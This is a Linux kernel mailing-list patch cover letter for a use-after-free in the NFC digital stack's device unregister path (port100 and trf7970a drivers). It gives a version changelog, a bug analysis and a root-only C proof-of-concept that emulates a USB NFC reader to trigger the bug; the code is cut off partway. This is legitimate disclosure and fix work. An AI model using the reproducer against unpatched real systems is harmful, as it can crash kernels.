Authentication-Results: smtp.subspace.kernel.org; arc=none smtp.remote-ip=209.85.216.41
ARC-Seal: i=1; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=none;
	t=1797527099;
	b=5YYNwAZTnu9cKAxDzPMOwpYpcdplBEg68gM1+ORjrvfBt5Bb2IprhMG+eTKrYer69puj
	 /ZfhaoqucJCkbWgt+Xbe/ZEo1daCLl2r2V21XIodABPRMHQUWxi5FWd2+Yiz3EGqJrGEJ
	 xkQ5kA4cxK6Qo6Wr0ibTjAmvdZPBwNKQ2I83mctE5F+R8f59ySsWiIy/f3UFpcxhueKEh
	 AQBUsJB8r1VQLOiwM9pEAuDCqPIrNOXQuMMj4n+kzgR2XuhTvPrQ3XF3XtXMr4Gtag4z5
	 v05l8gD7DNPlgJW7hBdK0O9j2hHGNvWWNoWaBUUYcR4t1TeSop2bCkE9bT73GkVNOag==
ARC-Message-Signature: i=1; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1797527099;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Forwarded-Encrypted:X-Gm-Message-State:X-Gm-Gg:X-Received:Received:
	 From:To:Cc:Date:Message-ID:Subject:MIME-Version:Content-Type:
	 Content-Transfer-Encoding;
	bh=Twfc/f5ct+QX2HPu7fX9sVFjD0sxiFvEgF6DQsAsIsY=;
	b=rwI0hQQWPL+MYpG4X3AsSG+hPLLBtwyT3V2EUACs7sBp5ZVT5Woff5QW2ryD46jYVXh1
	 Lt1lLjQOT/L8gBoaUD+hggI5e9lxCrp33+9dWhJu7GI74lXqEHjySVOaORW04H88dFuGf
	 iy57H46w9plVcsWbvI+AK6nMtEJ+Nn1dRZMBO/AyJPuOiMUW+vJlRo/05PTSOrCT1uhpT
	 sVxG8I2omlCpByMODRMA0t0Lcl70r0FwECkWXpF+R9tcDNXeaHBnByfArAH6GbX2YMgMk
	 hMHJwBQsJC5oeZ8yfvAZL8g11787PvaMxVDBuIu/3PW3UIeOPk8zb6/1Odc4gotOy5w==
ARC-Authentication-Results: i=1; smtp.subspace.kernel.org; 
	dmarc=pass header.from=gmail.com;
	spf=pass smtp.mailfrom=gmail.com;
	dkim=pass header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=z8Ffao+H;
	arc=none smtp.remote-ip=209.85.216.41
Received: from mail-pj1-f41.google.com (mail-pj1-f41.google.com [209.85.216.41])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 1AA1E606A85D
	for <stable@vger.kernel.org>; Thu, 17 Dec 2026 17:04:57 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 1AA1E606A85D
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=none dis=none) header.from=gmail.com
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=gmail.com
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=z8Ffao+H
Received: by mail-pj1-f41.google.com with SMTP id 98e67ed59e1d1-3b40f4d4b5dso423959a91.1
        for <stable@vger.kernel.org>; Thu, 17 Dec 2026 09:04:57 -0800 (PST)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=gmail.com; s=20260707; t=1797527097; x=1798131897; darn=vger.kernel.org;
        h=content-transfer-encoding:content-type:mime-version:subject
         :message-id:date:cc:to:from:from:to:cc:subject:date:message-id
         :reply-to:content-type;
        bh=Twfc/f5ct+QX2HPu7fX9sVFjD0sxiFvEgF6DQsAsIsY=;
        b=z8Ffao+H2xuo6ZKM++i8il6HUlUQlpBe7KBvUBZJTKC50/AqCfSAqVicoYT8jsjfz8
         53/c0Kg5a6vvt2vDDEL3cIn16Ac+SRxX1Fe/KK6oEqeCz8WgjqYLOtJ8BA/0C0SA0R2b
         7jJFMfJa5MMuypa3I6dGaC2tC33UmjUm27jlSuzedAJKLNTjF/nuULfm7Ud3i62YTAIh
         GJ2JbDYxD6siz9vjOdAn6/S/RKSjSn+A/OfMV+tmHLM7jpIiTFNLCAfRKLzzEXBaRBGh
         w0rWPrsPRc6KeWBsH3GuJhJE+Izyj5oc9KarOh+n6hV5OcJOCpiDT9btmNOAnMd9K+3/
         et0g==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1797527097; x=1798131897;
        h=content-transfer-encoding:content-type:mime-version:subject
         :message-id:date:cc:to:from:x-gm-gg:x-gm-message-state:from:to:cc
         :subject:date:message-id:reply-to:content-type;
        bh=Twfc/f5ct+QX2HPu7fX9sVFjD0sxiFvEgF6DQsAsIsY=;
        b=NJPHtCnbl7izYp0cZ8xNsYCCVSSCkB/6g4pJzwiu9X8swH6aV0+wbql2ZTmkE2AsMM
         rRlMGuzBxPoeA+8q21Gj4AZz3tRU45ihQM1dvDVqnURA5XYVtTrEth8NRPx7eO3nDe4s
         FlOI/AQ/5qfGBbdtQsXPgneN1n7CZVzduzNzthdxJUye9+FfursqXMrHQ3PspD2ME3B2
         66dvYQQ3sIuh0jQktNLsAhFnae20VaZ2f8MIJh6dX9E+f8oq26qzAvYrduIEZH/sbmSf
         g1pPLPNKMIu+18lZlbzO4RtbTTJVBDI3YkLb+rszDQoEkFCayVVqTrsRZ8xmuAlWLGQ/
         otXQ==
X-Forwarded-Encrypted: i=1; AL+hErFUcc+KL4EBMxfyVGyAFJvuKVXEVp6rqckTIbS21M8PhMQZPFjpRQqDoJLQN3BHFULb43uOCtI=@vger.kernel.org
X-Gm-Message-State: AB4q+uGlfog6Qa6NU6gqyKF+dVL8OXwlkWjnIQoqHMXo2A1Y5BYSmeBX
	8HsU8aHcE8A+AAXIcfzCkB9cHxEqsuc1oHaC6fXi86niUjcgrR4ljdhi
X-Gm-Gg: AZFdTZc4b1jwIV0iKrPV+pdvOBI4IQ2reV1Qri7ENaxQDLnWW1NGpFf3no2UEef3Zri
	cK1KvfentOlJ6M+qJa6iDtEJRo/HUPzt987qrwe9gZmLTTBBK0zxPqeVvsCBwb+ZzcEJiXxV4Ui
	0SDsw/l86QqM/RT1VxjJwopp4YPWRguXKUPUWbDvAsXluFpB6xWQtiNgAzhbH5T8dd2hCyJioIq
	kcH4Bo4iTUo+H9jQmWcpwMOs+N22faUiizVZR7k5cLpIWlcKFfsVzyPh6EPTUw2oh6sSAqMcGqu
	D06v66z9e+WChFTV2mrgSLf+WKu2pHIBdUWY6JL7CA34b/u9Gmhpdk0aXHaiygODLaVIMf+zRu0
	mKr42rSuWtr80fLAgi7xzEUKm5c2jSAH4kM7AvRs6Enmufs7RfzLZk7oXeW9J78eWpxw9QeKlVG
	KtCBTX/4e/Mnosj+TkegWCE7Ak/0pJVr5DvPwEMmhC7jp7whXlek1hQJj6fQSH2ZiCpnVZfqV4d
	WRwVyFLf07BiG9UWDx6To7ltxRaiwD8BKRZwyGzI/NogGmt/1yRzuacEqsRZDZGX+isJtst8KvV
	ahGF9I1z0uF8cXbbFK2gExdWoFsycOdTdMwE+tOd4ktSpc7B7FbK21/fJbA5gaTEIuwZ7l4pViB
	wrClYlZJcJUJKNPf81vooWWbltwPrCS0=
X-Received: by 2002:a17:90b:2552:b0:3b3:b858:cc92 with SMTP id 98e67ed59e1d1-3b9701fa4bemr2040511a91.63.1797527096778;
        Thu, 17 Dec 2026 09:04:56 -0800 (PST)
Received: from cover.eml (n058152022226.netvigator.com. [58.152.22.226])
        by smtp.gmail.com with ESMTPSA id d2e1a72fcca58-8ef797055f3sm8784666b3a.16.2026.12.17.09.04.51
        (version=TLS1_3 cipher=TLS_AES_256_GCM_SHA384 bits=256/256);
        Thu, 17 Dec 2026 09:04:56 -0800 (PST)
From: Yuqi Xu <xuyuqiabc@gmail.com>
To: netdev@vger.kernel.org,
    oe-linux-nfc@lists.linux.dev
Cc: David Heidelberg <david@ixit.cz>,
    Mark Greer <mgreer@animalcreek.com>,
    "David S. Miller" <davem@davemloft.net>,
    Eric Dumazet <edumazet@kernel.org>,
    Jakub Kicinski <kuba@kernel.org>,
    Paolo Abeni <pabeni@redhat.com>,
    Willem de Bruijn <willemb@google.com>,
    Simon Horman <horms@kernel.org>,
    linux-wireless@vger.kernel.org,
    stable@vger.kernel.org,
    Vega <vega@nebusec.ai>,
    Ren Wei <weir@nebusec.ai>,
    xuyq21@lenovo.com
Date: Thu, 17 Dec 2026 23:49:42 +0800
Message-ID: <cover.1797522582.git.xuyuqiabc@gmail.com>
Subject: [PATCH net v7 0/1] nfc: digital: fix use-after-free in unregister
X-Mailing-List: stable@vger.kernel.org
List-Id: <stable.vger.kernel.org>
List-Post: <mailto:stable@vger.kernel.org>
List-Help: <mailto:stable+help@vger.kernel.org>
List-Subscribe: <mailto:stable+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:stable+unsubscribe@vger.kernel.org>
List-Owner: <mailto:stable+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8
Content-Transfer-Encoding: 8bit

Hi Linux kernel maintainers,

We found an issue in net/nfc/digital_core.c. The reproducer requires
root: it uses raw-gadget and driver unbind, which fail from an
unprivileged user and from a user namespace. Command submission and
completion on a live device are unchanged by the fix; the behaviour
change is that shutdown() now completes a pending command, including an
MD listen on suspend, instead of leaving the chip powered.

This bug is tracked at: https://bugtracker.nebusec.ai/f/822

We will provide detailed information about the bug
in this email, along with a PoC to trigger it.

Changes in v7:
- Drop an unrequested trailer at David Heidelberg's request.
- Reword the MD listen paragraph to describe this commit without
  version/series wording, and mention the rx_skb cleanup on failed
  submission (Clashiko).
- Update the nfc_digital_unregister_device() comment to cover both
  abort_cmd() and driver removal serialization (Clashiko).
- Move the new bool declarations in trf7970a_send_cmd() before the
  existing prefix/len declarations to keep declaration order.
- v6 Link: https://lore.kernel.org/all/cover.1797233951.git.xuyuqiabc@gmail.com/

Changes in v6:
- Clashiko (Low): an MD listen is completed by shutdown, not by
  trf7970a_abort_cmd(); remove() calls shutdown() first, so abort_cmd()
  only sees PWR_OFF there. Drop the added LISTENING_MD case; a stop-poll
  during an MD listen therefore still waits for the command timeout, as
  before this series.
- v5 Link: https://lore.kernel.org/all/cover.1796826345.git.xuyuqiabc@gmail.com/

Changes in v5:
- Sashiko/Clashiko (Medium): set ignore_timeout unconditionally in
  trf7970a_shutdown(), including the RF_OFF/PWR_OFF default path, so a
  running timeout handler cannot move the state back to IDLE and let a
  new command re-arm the timeout after remove synchronized it.
- Complete a command that abort_cmd() left pending in shutdown, clear
  cb_arg after completion, and guard duplicate completions. This avoids
  a queue blocked across suspend and skb leaks on remove.
- Clear a failed send_cmd()/tg_listen() submission so a stale cb_arg is
  not treated as in-flight, and preserve the original state across the
  shutdown completion to keep runtime-PM balanced.
- v4 Link: https://lore.kernel.org/all/cover.1796731134.git.xuyuqiabc@gmail.com/

Changes in v4:
- Simon Horman: return from trf7970a_issue_eof() after completing the
  command on an error, so it cannot complete the same digital_cmd twice
  and re-arm the timeout for a completed command (High).
- Simon Horman: drop the redundant cancel_delayed_work()/ignore_timeout
  stores from abort and shutdown; the store in
  trf7970a_send_upstream() is what protects those paths (Low).
- v3 Link: https://lore.kernel.org/all/cover.1795253714.git.xuyuqiabc@gmail.com/

Changes in v3:
- Preserve ignore_timeout when a timeout handler is already running:
  shutdown and abort must not clear the flag set by the IRQ path (High).
- Mark the command complete before invoking its callback, and cancel the
  timeout work before unregister (earlier than v2), so a running timeout
  handler cannot deliver a second completion into a freed command (High).
- Document that abort_cmd() may rely on the driver's removal
  serialization; describe the MD listening behaviour changes for stable
  backports (Low).
- v2 Link: https://lore.kernel.org/all/cover.1793112510.git.xuyuqiabc@gmail.com/

Changes in v2:
- Fix a trf7970a timer/remove race reported by Sashiko and Clashiko
  (High): the delayed timeout work is now stopped after
  nfc_digital_unregister_device() instead of before taking trf->lock,
  so an IRQ or command path cannot re-arm it after shutdown and before
  the device is freed.
- Free cmd->resp for a command whose completion work was cancelled, and
  cmd->req for a command that was never submitted to the driver
  (Medium).
- Use READ_ONCE()/WRITE_ONCE() for nfc_dev->shutting_down, which is
  read under cmd_lock but written under the device lock (Low).
- Document the unregister-time requirement that abort_cmd() must not
  leave the completion callback armed or running (Low).
- v1 Link: https://lore.kernel.org/all/cover.1791172164.git.xuyuqiabc@gmail.com/

This version no longer carries Simon's Reviewed-by from his review of
v1, because the trf7970a behaviour changed since then. Simon, could you
review this version?

---- details below ----

Bug details:

nfc_digital_unregister_device() cancels the poll, command, and
completion work items, then frees every digital_cmd still queued. It
does not abort a command the driver has already accepted.

Weiming Shi posted a fix for the workqueue re-arm half of this bug in
July. Sashiko's review of that patch noted that the driver's asynchronous
completion can still write cmd->resp after the command is freed. This
version also aborts or quiesces the in-flight driver command and drains its
completion, so both halves are covered.

digital_wq_cmd() passes that object to the driver as the completion
argument. digital_send_cmd_complete() later stores the response with
cmd->resp = resp. Once unregister has freed cmd, that store is a
use-after-free.

On Port100 the URB handler does not call into the digital stack
itself. It queues port100_wq_cmd_complete. Disconnect then returns,
and devm frees struct port100 while that embedded work_struct is
still active. The log below is the resulting ODEBUG warning, with
panic_on_warn set; it is trimmed before the middle frames. That work
would call back into the freed command, which is why keeping it
active across the free is the first half of the problem.

trf7970a has the same problem through a delayed timeout work and its
IRQ thread. Its MD listening state was handled by neither abort_cmd()
nor shutdown(), so shutdown() now completes the pending command through
cb_arg and switches the RF off, and remove() cancels the timeout work
before unregister frees anything.

Reproducer:

  make
  # as root in the guest
  ./poc.sh

Build the static binary with gcc -O2 -static -o poc poc.c; poc.sh
loads dummy_hcd and raw_gadget, enables panic_on_warn, and runs it as
root. It emulates a Sony Port100 on dummy_hcd, brings the NFC device
up, starts a poll, withholds the in-flight IN_COMM_RF response, and
unbinds drivers/port100. The log below is from that run, on
6.6.113-gae5e8e39e063 in a QEMU guest with panic_on_warn=1; we did not
re-run the reproducer on the base tree of this series.

------BEGIN poc.c------
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/genetlink.h>
#include <linux/netlink.h>
#include <linux/nfc.h>
#include <linux/usb/ch9.h>
#include <pthread.h>
#include <sched.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#ifndef ARRAY_SIZE
#define ARRAY_SIZE(x) (sizeof(x) / sizeof((x)[0]))
#endif

#define UDC_NAME_LENGTH_MAX 128
struct usb_raw_init {
	uint8_t driver_name[UDC_NAME_LENGTH_MAX];
	uint8_t device_name[UDC_NAME_LENGTH_MAX];
	uint8_t speed;
};

enum usb_raw_event_type {
	USB_RAW_EVENT_INVALID = 0,
	USB_RAW_EVENT_CONNECT = 1,
	USB_RAW_EVENT_CONTROL = 2,
};

struct usb_raw_event {
	uint32_t type;
	uint32_t length;
	uint8_t data[0];
};

struct usb_raw_ep_io {
	uint16_t ep;
	uint16_t flags;
	uint32_t length;
	uint8_t data[0];
};

#define USB_RAW_IOCTL_INIT _IOW('U', 0, struct usb_raw_init)
#define USB_RAW_IOCTL_RUN _IO('U', 1)
#define USB_RAW_IOCTL_EVENT_FETCH _IOR('U', 2, struct usb_raw_event)
#define USB_RAW_IOCTL_EP0_WRITE _IOW('U', 3, struct usb_raw_ep_io)
#define USB_RAW_IOCTL_EP0_READ _IOWR('U', 4, struct usb_raw_ep_io)
#define USB_RAW_IOCTL_EP_ENABLE _IOW('U', 5, struct usb_endpoint_descriptor)
#define USB_RAW_IOCTL_EP_WRITE _IOW('U', 7, struct usb_raw_ep_io)
#define USB_RAW_IOCTL_EP_READ _IOWR('U', 8, struct usb_raw_ep_io)
#define USB_RAW_IOCTL_CONFIGURE _IO('U', 9)
#define USB_RAW_IOCTL_VBUS_DRAW _IOW('U', 10, uint32_t)

#define USB_MAX_PACKET_SIZE 4096
struct usb_raw_control_event {
	struct usb_raw_event inner;
	struct usb_ctrlrequest ctrl;
	uint8_t data[USB_MAX_PACKET_SIZE];
};

struct usb_raw_ep_io_data {
	struct usb_raw_ep_io inner;
	uint8_t data[USB_MAX_PACKET_SIZE];
};

#define NLA_ALIGNTO 4
#define NLA_ALIGN(len) (((len) + NLA_ALIGNTO - 1) & ~(NLA_ALIGNTO - 1))

static uint16_t le16_checksum_rule(uint16_t value)
{
	uint8_t low = (uint8_t)(value & 0xff);
	uint8_t high = (uint8_t)((value >> 8) & 0xff);
	return (uint8_t)(~(low + high) + 1);
}

static uint8_t sum_checksum_rule(const uint8_t *data, size_t len)
{
	uint8_t sum = 0;
	size_t i;

	for (i = 0; i < len; i++)
		sum += data[i];

	return (uint8_t)(~sum + 1);
}

struct port100_ctx {
	int fd;
	int ep_in;
	int ep_out;
	volatile bool configured;
	volatile bool running;
	volatile bool saw_in_comm_rf;
	pthread_mutex_t lock;
	pthread_cond_t cond;
};

struct hog_ctx {
	volatile bool run;
	int cpu;
};

static const uint8_t ack_frame[6] = {0x00, 0x00, 0xff, 0x00, 0xff, 0x00};

static int raw_ep0_write(int fd, const void *data, uint32_t len)
{
	struct usb_raw_ep_io_data io;

	memset(&io, 0, sizeof(io));
	io.inner.ep = 0;
	io.inner.flags = 0;
	if (len > sizeof(io.data))
		len = 0;
	io.inner.length = len;
	if (len)
		memcpy(io.data, data, len);

	return ioctl(fd, USB_RAW_IOCTL_EP0_WRITE, &io);
}

static int raw_ep0_read(int fd, uint32_t len)
{
	struct usb_raw_ep_io_data io;

	memset(&io, 0, sizeof(io));
	io.inner.ep = 0;
	io.inner.flags = 0;
	if (len > sizeof(io.data))
		len = sizeof(io.data);
	io.inner.length = len;

	return ioctl(fd, USB_RAW_IOCTL_EP0_READ, &io);
}

static int raw_ep_write(int fd, int ep, const void *data, uint32_t len)
{
	struct usb_raw_ep_io_data io;

	memset(&io, 0, sizeof(io));
	io.inner.ep = ep;
	io.inner.flags = 0;
	if (len > sizeof(io.data))
		len = sizeof(io.data);
	io.inner.length = len;
	if (len)
		memcpy(io.data, data, len);

	return ioctl(fd, USB_RAW_IOCTL_EP_WRITE, &io);
}

static int raw_ep_read(int fd, int ep, uint8_t *buf, uint32_t *len)
{
	struct usb_raw_ep_io_data io;
	uint32_t in_len = *len;
	int rv;

	memset(&io, 0, sizeof(io));
	io.inner.ep = ep;
	io.inner.flags = 0;
	if (in_len > sizeof(io.data))
		in_len = sizeof(io.data);
	io.inner.length = in_len;

	rv = ioctl(fd, USB_RAW_IOCTL_EP_READ, &io);
	if (rv < 0)
		return rv;

	if (io.inner.length > *len)
		io.inner.length = *len;
	memcpy(buf, io.data, io.inner.length);
	*len = io.inner.length;

	return 0;
}

static int send_ack(struct port100_ctx *ctx)
{
	return raw_ep_write(ctx->fd, ctx->ep_in, ack_frame, sizeof(ack_frame));
}

static size_t build_port100_response(uint8_t cmd, const uint8_t *payload,
				     size_t payload_len, uint8_t *out,
				     size_t out_sz)
{
	uint16_t datalen;
	size_t total;
	uint8_t dsum;

	datalen = (uint16_t)(2 + payload_len);
	total = 8 + datalen + 2;
	if (out_sz < total)
		return 0;

	out[0] = 0x00;
	out[1] = 0x00;
	out[2] = 0xff;
	out[3] = 0xff;
	out[4] = 0xff;
	out[5] = (uint8_t)(datalen & 0xff);
	out[6] = (uint8_t)((datalen >> 8) & 0xff);
	out[7] = (uint8_t)le16_checksum_rule(datalen);
	out[8] = 0xd7;
	out[9] = (uint8_t)(cmd + 1);
	if (payload_len)
		memcpy(&out[10], payload, payload_len);
	dsum = sum_checksum_rule(&out[8], datalen);
	out[8 + datalen] = dsum;
	out[8 + datalen + 1] = 0x00;

	return total;
}

static int send_port100_response(struct port100_ctx *ctx, uint8_t cmd,
				 const uint8_t *payload, size_t payload_len)
{
	uint8_t frame[128];
	size_t len;

	len = build_port100_response(cmd, payload, payload_len, frame,
				     sizeof(frame));
	if (!len)
		return -EINVAL;

	return raw_ep_write(ctx->fd, ctx->ep_in, frame, (uint32_t)len);
}

static bool is_out_control_request(const struct usb_ctrlrequest *ctrl)
{
	return !(ctrl->bRequestType & USB_DIR_IN);
}

static void fill_string_desc(uint8_t idx, uint8_t *buf, uint16_t *len)
{
	static const uint8_t lang0[] = {0x04, USB_DT_STRING, 0x09, 0x04};
	const char *s;
	size_t i;
	size_t n;

	if (idx == 0) {
		memcpy(buf, lang0, sizeof(lang0));
		*len = sizeof(lang0);
		return;
	}

	switch (idx) {
	case 1:
		s = "Sony";
		break;
	case 2:
		s = "RC-S380";
		break;
	case 3:
		s = "0001";
		break;
	default:
		*len = 0;
		return;
	}

	n = strlen(s);
	buf[0] = (uint8_t)(2 + n * 2);
	buf[1] = USB_DT_STRING;
	for (i = 0; i < n; i++) {
		buf[2 + i * 2] = (uint8_t)s[i];
		buf[3 + i * 2] = 0;
	}
	*len = buf[0];
}

static int handle_control_event(struct port100_ctx *ctx,
				const struct usb_ctrlrequest *ctrl)
{
	uint16_t w_value = le16toh(ctrl->wValue);
	uint16_t w_index = le16toh(ctrl->wIndex);
	uint16_t w_length = le16toh(ctrl->wLength);
	uint8_t desc_type = (uint8_t)(w_value >> 8);
	uint8_t desc_idx = (uint8_t)(w_value & 0xff);
	uint8_t resp[256];
	uint16_t resp_len = 0;
	int rv;

	static const struct usb_device_descriptor dev_desc = {
		.bLength = sizeof(struct usb_device_descriptor),
		.bDescriptorType = USB_DT_DEVICE,
		.bcdUSB = 0x0200,
		.bDeviceClass = 0,
		.bDeviceSubClass = 0,
		.bDeviceProtocol = 0,
		.bMaxPacketSize0 = 64,
		.idVendor = 0x054c,
		.idProduct = 0x06c1,
		.bcdDevice = 0x0001,
		.iManufacturer = 1,
		.iProduct = 2,
		.iSerialNumber = 3,
		.bNumConfigurations = 1,
	};

	struct {
		struct usb_config_descriptor config;
		struct usb_interface_descriptor intf;
		struct usb_endpoint_descriptor ep_out;
		struct usb_endpoint_descriptor ep_in;
	} __attribute__((packed)) cfg_desc = {
		.config = {
			.bLength = sizeof(struct usb_config_descriptor),
			.bDescriptorType = USB_DT_CONFIG,
			.wTotalLength = sizeof(cfg_desc),
			.bNumInterfaces = 1,
			.bConfigurationValue = 1,
			.iConfiguration = 0,
			.bmAttributes = USB_CONFIG_ATT_ONE,
			.bMaxPower = 50,
		},
		.intf = {
			.bLength = sizeof(struct usb_interface_descriptor),
			.bDescriptorType = USB_DT_INTERFACE,
			.bInterfaceNumber = 0,
			.bAlternateSetting = 0,
			.bNumEndpoints = 2,
			.bInterfaceClass = USB_CLASS_VENDOR_SPEC,
			.bInterfaceSubClass = 0,
			.bInterfaceProtocol = 0,
			.iInterface = 0,
		},
		.ep_out = {
			.bLength = sizeof(struct usb_endpoint_descriptor),
			.bDescriptorType = USB_DT_ENDPOINT,
			.bEndpointAddress = 0x02,
			.bmAttributes = USB_ENDPOINT_XFER_BULK,
			.wMaxPacketSize = 512,
			.bInterval = 0,
		},
		.ep_in = {
			.bLength = sizeof(struct usb_endpoint_descriptor),
			.bDescriptorType = USB_DT_ENDPOINT,
			.bEndpointAddress = 0x81,
			.bmAttributes = USB_ENDPOINT_XFER_BULK,
			.wMaxPacketSize = 512,
			.bInterval = 0,
		},
	};

	if ((ctrl->bRequestType & USB_TYPE_MASK) == USB_TYPE_STANDARD) {
		switch (ctrl->bRequest) {
		case USB_REQ_GET_DESCRIPTOR:
			switch (desc_type) {
			case USB_DT_DEVICE:
				memcpy(resp, &dev_desc, sizeof(dev_desc));
				resp_len = sizeof(dev_desc);
				break;
			case USB_DT_CONFIG:
				memcpy(resp, &cfg_desc, sizeof(cfg_desc));
				resp_len = sizeof(cfg_desc);
				break;
			case USB_DT_STRING:
				fill_string_desc(desc_idx, resp, &resp_len);
				break;
			default:
				resp_len = 0;
				break;
			}
			break;
		case USB_REQ_SET_CONFIGURATION:
			if (w_value == 1 && !ctx->configured) {
				struct usb_endpoint_descriptor ep;
				uint32_t power = 250;

				ioctl(ctx->fd, USB_RAW_IOCTL_VBUS_DRAW, power);
				ioctl(ctx->fd, USB_RAW_IOCTL_CONFIGURE, 0);

				memset(&ep, 0, sizeof(ep));
				ep.bLength = sizeof(ep);
				ep.bDescriptorType = USB_DT_ENDPOINT;
				ep.bEndpointAddress = 0x81;
				ep.bmAttributes = USB_ENDPOINT_XFER_BULK;
				ep.wMaxPacketSize = htole16(512);
				ctx->ep_in = ioctl(ctx->fd, USB_RAW_IOCTL_EP_ENABLE, &ep);

				memset(&ep, 0, sizeof(ep));
				ep.bLength = sizeof(ep);
				ep.bDescriptorType = USB_DT_ENDPOINT;
				ep.bEndpointAddress = 0x02;
				ep.bmAttributes = USB_ENDPOINT_XFER_BULK;
				ep.wMaxPacketSize = htole16(512);
				ctx->ep_out = ioctl(ctx->fd, USB_RAW_IOCTL_EP_ENABLE, &ep);

				if (ctx->ep_in >= 0 && ctx->ep_out >= 0)
					ctx->configured = true;
			}
			break;
		case USB_REQ_GET_INTERFACE:
			resp[0] = 0;
			resp_len = 1;
			break;
		case USB_REQ_SET_INTERFACE:
			break;
		default:
			break;
		}
	}

	if (is_out_control_request(ctrl))
		rv = raw_ep0_read(ctx->fd, w_length);
	else {
		if (resp_len > w_length)
			resp_len = w_length;
		rv = raw_ep0_write(ctx->fd, resp, resp_len);
	}

	(void)w_index;
	return rv;
}

static void *bulk_thread_fn(void *arg)
{
	struct port100_ctx *ctx = arg;
	uint8_t inbuf[USB_MAX_PACKET_SIZE];
	uint8_t payload[16];

	while (ctx->running) {
		uint32_t len = sizeof(inbuf);
		int rv;
		uint8_t cmd;

		rv = raw_ep_read(ctx->fd, ctx->ep_out, inbuf, &len);
		if (rv < 0) {
			if (ctx->running)
				fprintf(stderr, "ep_read failed: %d (%s)\n", errno,
					strerror(errno));
			break;
		}

		if (len < 10)
			continue;
		cmd = inbuf[9];
		fprintf(stderr, "[usb] cmd 0x%02x len=%u\n", cmd, len);

		if (cmd == 0x04) {
			pthread_mutex_lock(&ctx->lock);
			ctx->saw_in_comm_rf = true;
			pthread_cond_broadcast(&ctx->cond);
			pthread_mutex_unlock(&ctx->lock);
			fprintf(stderr, "[usb] saw IN_COMM_RF, withholding ack/resp\n");
			continue;
		}

		if (send_ack(ctx) < 0) {
			fprintf(stderr, "send_ack failed: %s\n", strerror(errno));
			break;
		}

		switch (cmd) {
		case 0x28: {
			uint64_t mask = htobe64(0x3);
			if (send_port100_response(ctx, cmd, (const uint8_t *)&mask,
						 sizeof(mask)) < 0)
				goto out;
			break;
		}
		case 0x20: {
			uint16_t fw = htole16(0x0101);
			if (send_port100_response(ctx, cmd, (const uint8_t *)&fw,
						 sizeof(fw)) < 0)
				goto out;
			break;
		}
		default:
			payload[0] = 0x00;
			if (send_port100_response(ctx, cmd, payload, 1) < 0)
				goto out;
			break;
		}
	}

out:
	return NULL;
}

static int choose_udc(char *out, size_t out_sz)
{
	DIR *d;
	struct dirent *de;

	d = opendir("/sys/class/udc");
	if (!d)
		return -1;

	while ((de = readdir(d)) != NULL) {
		if (de->d_name[0] == '.')
			continue;
		if (strncmp(de->d_name, "dummy_udc.", 10) == 0) {
			snprintf(out, out_sz, "%s", de->d_name);
			closedir(d);
			return 0;
		}
	}

	closedir(d);
	return -1;
}

static int setup_raw_gadget(struct port100_ctx *ctx)
{
	struct usb_raw_init arg;
	char udc_name[128] = {0};
	int rv;

	ctx->fd = open("/dev/raw-gadget", O_RDWR);
	if (ctx->fd < 0)
		return -1;

	if (choose_udc(udc_name, sizeof(udc_name)) < 0)
		snprintf(udc_name, sizeof(udc_name), "dummy_udc.0");

	memset(&arg, 0, sizeof(arg));
	strncpy((char *)arg.driver_name, "dummy_udc", sizeof(arg.driver_name) - 1);
	strncpy((char *)arg.device_name, udc_name, sizeof(arg.device_name) - 1);
	arg.speed = USB_SPEED_HIGH;

	rv = ioctl(ctx->fd, USB_RAW_IOCTL_INIT, &arg);
	if (rv < 0)
		return -1;
	rv = ioctl(ctx->fd, USB_RAW_IOCTL_RUN, 0);
	if (rv < 0)
		return -1;

	fprintf(stderr, "raw gadget running on %s\n", udc_name);
	return 0;
}

static int wait_until_configured(struct port100_ctx *ctx, int timeout_sec)
{
	struct timespec start;

	clock_gettime(CLOCK_MONOTONIC, &start);

	while (!ctx->configured) {
		struct usb_raw_control_event event;
		struct timespec now;
		int elapsed;
		int rv;

		memset(&event, 0, sizeof(event));
		event.inner.length = sizeof(event.ctrl) + sizeof(event.data);
		rv = ioctl(ctx->fd, USB_RAW_IOCTL_EVENT_FETCH, &event);
		if (rv < 0)
			return -1;

		if (event.inner.type != USB_RAW_EVENT_CONTROL)
			continue;

		if (handle_control_event(ctx, &event.ctrl) < 0)
			return -1;

		clock_gettime(CLOCK_MONOTONIC, &now);
		elapsed = (int)(now.tv_sec - start.tv_sec);
		if (elapsed > timeout_sec)
			return -1;
	}

	fprintf(stderr, "raw gadget configured: ep_in=%d ep_out=%d\n",
		ctx->ep_in, ctx->ep_out);
	return 0;
}

static int scan_nfc_indices(int *out, int max)
{
	DIR *d;
	struct dirent *de;
	int n = 0;

	d = opendir("/sys/class/nfc");
	if (!d)
		return 0;

	while ((de = readdir(d)) != NULL) {
		if (strncmp(de->d_name, "nfc", 3) != 0)
			continue;
		if (n < max)
			out[n++] = atoi(de->d_name + 3);
	}

	closedir(d);
	return n;
}

static int wait_new_nfc_index(int baseline_max, int timeout_sec)
{
	int i;
